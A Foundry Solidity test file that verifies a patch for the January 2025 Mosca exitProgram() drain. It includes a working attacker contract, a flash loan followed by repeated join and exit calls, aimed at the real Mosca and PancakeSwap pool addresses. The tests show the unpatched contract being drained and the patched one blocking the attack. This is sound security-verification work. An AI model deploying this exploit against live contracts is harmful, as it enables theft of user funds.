// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Mosca (Jan 2025) exitProgram() drain.
//
// The fix (patch/fix.diff): exitProgram() no longer calls withdrawAll(), which paid
// `balance + balanceUSDT + balanceUSDC` in real stablecoin but never zeroed the two fiat
// credits. This is what Mosca's redeployed contract (0xd8791F0C…40B9) does. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/Mosca.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-01-Mosca_exp -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMoscaP {
    function join(uint256 amount, uint256 _refCode, uint8 fiat, bool enterpriseJoin) external;
    function buy(uint256 amount, bool buyFiat, uint8 fiat) external;
    function exitProgram() external;
    function withdrawFiat(uint256 amount, bool isFiat, uint8 fiatToWithdraw) external;
    function getRewardQueue() external view returns (address[] memory);
    function users(address)
        external
        view
        returns (
            uint256 balance,
            uint256 balanceUSDT,
            uint256 balanceUSDC,
            uint256 nextDeadline,
            uint256 bonusDeadline,
            uint256 runningCount,
            uint256 inviteCount,
            uint256 refCode,
            uint256 collectiveCode,
            address walletAddress,
            bool enterprise
        );
}

interface IPancakeV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

address constant USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant MOSCA = 0x1962b3356122d6A56f978e112d14f5E23a25037D;
address constant PANCAKE_POOL = 0x92b7807bF19b7DDdf89b706143896d05228f3121;

/// The DeFiHackLabs attack from test/Mosca_exp.sol, moved into its own contract so it can
/// run against both versions (same calls, same amounts).
contract MoscaAttacker {
    function run() external {
        IERC20Min(USDC).approve(MOSCA, type(uint256).max);
        IMoscaP(MOSCA).join(30 ether, 0, 2, false);
        IPancakeV3PoolFlash(PANCAKE_POOL).flash(address(this), 0, 1000 ether, abi.encode(uint256(1000 ether)));
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes memory data) external {
        uint256 amount = abi.decode(data, (uint256));
        IMoscaP(MOSCA).buy(amount, true, 2);
        IMoscaP(MOSCA).exitProgram();
        for (uint256 i = 0; i < 20; i++) {
            IMoscaP(MOSCA).join(30 ether, 0, 2, false);
            IMoscaP(MOSCA).exitProgram();
        }
        IERC20Min(USDC).transfer(msg.sender, amount + fee1);
    }
}

contract MoscaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1962b3356122d6a56f978e112d14f5e23a25037d.hex";
    uint256 constant SEED = 30 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45_519_929);
        vm.label(MOSCA, "Mosca");
        vm.label(USDC, "USDC");
        vm.label(USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(MOSCA, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MoscaAttacker attacker) {
        attacker = new MoscaAttacker{salt: keccak256("mosca-patch")}();
        deal(USDC, address(attacker), SEED);
    }

    /// Control: the unpatched contract pays the same balanceUSDC credit on every exit.
    function test_vulnerable_exitReplaysFiatCredit() public {
        MoscaAttacker attacker = _newAttacker();
        uint256 moscaUsdcBefore = IERC20Min(USDC).balanceOf(MOSCA);
        uint256 moscaUsdtBefore = IERC20Min(USDT).balanceOf(MOSCA);

        attacker.run();

        uint256 attackerUsdc = IERC20Min(USDC).balanceOf(address(attacker));
        uint256 attackerUsdt = IERC20Min(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC", attackerUsdc, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", attackerUsdt, 18);
        emit log_named_decimal_uint("vulnerable: Mosca USDC lost", moscaUsdcBefore - IERC20Min(USDC).balanceOf(MOSCA), 18);
        emit log_named_decimal_uint("vulnerable: Mosca USDT lost", moscaUsdtBefore - IERC20Min(USDT).balanceOf(MOSCA), 18);
        assertGt(attackerUsdc, SEED + 11_000 ether, "vulnerable Mosca pays the credit out again and again");
        assertGt(attackerUsdt, 7_000 ether, "the USDT fallback is drained too");
    }

    /// The patched contract: exitProgram() pays nothing, the first loop join() cannot be
    /// funded and the whole attack reverts; Mosca keeps its USDC and USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MoscaAttacker attacker = _newAttacker();
        uint256 moscaUsdcBefore = IERC20Min(USDC).balanceOf(MOSCA);
        uint256 moscaUsdtBefore = IERC20Min(USDT).balanceOf(MOSCA);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", IERC20Min(USDC).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: Mosca USDC", IERC20Min(USDC).balanceOf(MOSCA), 18);
        emit log_named_decimal_uint("patched: Mosca USDT", IERC20Min(USDT).balanceOf(MOSCA), 18);
        assertEq(IERC20Min(USDC).balanceOf(address(attacker)), SEED, "attacker keeps only its seed");
        assertEq(IERC20Min(USDT).balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(IERC20Min(USDC).balanceOf(MOSCA), moscaUsdcBefore, "Mosca USDC untouched");
        assertEq(IERC20Min(USDT).balanceOf(MOSCA), moscaUsdtBefore, "Mosca USDT untouched");
    }

    /// The patched contract still works for an honest member: join, buy fiat credit,
    /// withdraw it with withdrawFiat() (which debits it), exit, and withdraw the rest.
    /// The credit can be taken out once, never twice.
    function test_patched_buyWithdrawExitStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(USDC, alice, 1030 ether);

        vm.startPrank(alice);
        IERC20Min(USDC).approve(MOSCA, type(uint256).max);
        IMoscaP(MOSCA).join(30 ether, 0, 2, false);
        IMoscaP(MOSCA).buy(1000 ether, true, 2);
        (,, uint256 credit,,,,,,,,) = IMoscaP(MOSCA).users(alice);
        assertEq(credit, uint256(1000 ether) * 1000 / 1015, "buy credits amount*1000/1015");

        // Withdraw part of the credit: it is debited and paid at the same *1000/1015 rate.
        uint256 usdcBefore = IERC20Min(USDC).balanceOf(alice);
        IMoscaP(MOSCA).withdrawFiat(500 ether, true, 2);
        (,, uint256 creditAfter,,,,,,,,) = IMoscaP(MOSCA).users(alice);
        assertEq(creditAfter, credit - 500 ether, "credit debited");
        assertEq(IERC20Min(USDC).balanceOf(alice), usdcBefore + uint256(500 ether) * 1000 / 1015, "paid out");

        // Exit: removed from the reward queue, no payout, the fiat credit is kept.
        usdcBefore = IERC20Min(USDC).balanceOf(alice);
        IMoscaP(MOSCA).exitProgram();
        assertEq(IERC20Min(USDC).balanceOf(alice), usdcBefore, "exit pays nothing");
        address[] memory queue = IMoscaP(MOSCA).getRewardQueue();
        for (uint256 i = 0; i < queue.length; i++) {
            assertTrue(queue[i] != alice, "alice left the reward queue");
        }
        (uint256 bal,, uint256 creditKept,,,,,,,,) = IMoscaP(MOSCA).users(alice);
        assertEq(bal, 0, "MOSCA balance reset on exit");
        assertEq(creditKept, creditAfter, "fiat credit survives exit");

        // The rest of the credit (above the 28 USDC floor) can still be withdrawn, once.
        uint256 rest = creditKept - 28 ether;
        IMoscaP(MOSCA).withdrawFiat(rest, true, 2);
        (,, uint256 creditFinal,,,,,,,,) = IMoscaP(MOSCA).users(alice);
        assertEq(creditFinal, 28 ether, "credit debited to the floor");
        vm.expectRevert(bytes("Insufficient balance"));
        IMoscaP(MOSCA).withdrawFiat(1 ether, true, 2);
        vm.stopPrank();
    }
}
